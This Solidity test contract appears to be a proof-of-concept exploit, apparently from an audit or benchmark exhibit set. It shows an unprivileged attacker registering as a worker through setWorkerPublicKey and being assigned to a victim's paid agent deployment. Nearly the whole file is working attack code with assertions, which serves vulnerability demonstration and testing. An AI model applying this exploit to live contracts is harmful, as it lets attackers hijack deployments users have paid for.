// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_467_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        uint256 attackerPk = 0xB0B;
        address attacker = vm.addr(attackerPk);
        address victim = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 cost = 100 ether;
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);

        mockToken.mint(victim, 1000 ether);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 workersBefore = blueprint.getWorkerAddresses().length;
        bool bypassOk = _bypass(
            "unprivilegedSetWorkerPublicKey",
            address(blueprint),
            abi.encodeWithSignature("setWorkerPublicKey(bytes)", bytes(hex"deadbeef"))
        );
        assertTrue(bypassOk, "setWorkerPublicKey bypass failed");
        assertGt(blueprint.getWorkerAddresses().length, workersBefore, "worker was not registered");

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(bytes(hex"cafebabe"));

        address[] memory workers = blueprint.getWorkerAddresses();
        bool attackerListed = false;
        for (uint256 i = 0; i < workers.length; i++) {
            if (workers[i] == attacker) {
                attackerListed = true;
                break;
            }
        }
        assertTrue(attackerListed, "attacker not listed as worker");

        bytes32 projectId = keccak256(abi.encodePacked("victim-project", victim, block.timestamp));
        string memory base64Proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";

        uint256 victimBalBefore = mockToken.balanceOf(victim);
        uint256 feeWalletBalBefore = mockToken.balanceOf(blueprint.feeCollectionWalletAddress());

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId,
            base64Proposal,
            attacker,
            serverURL,
            address(mockToken)
        );

        (, address deployWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(deployWorker, attacker, "attacker is not assigned as worker");
        assertEq(victimBalBefore - mockToken.balanceOf(victim), cost, "victim did not lose payment");
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()) - feeWalletBalBefore,
            cost,
            "fee wallet did not receive payment"
        );
    }
}
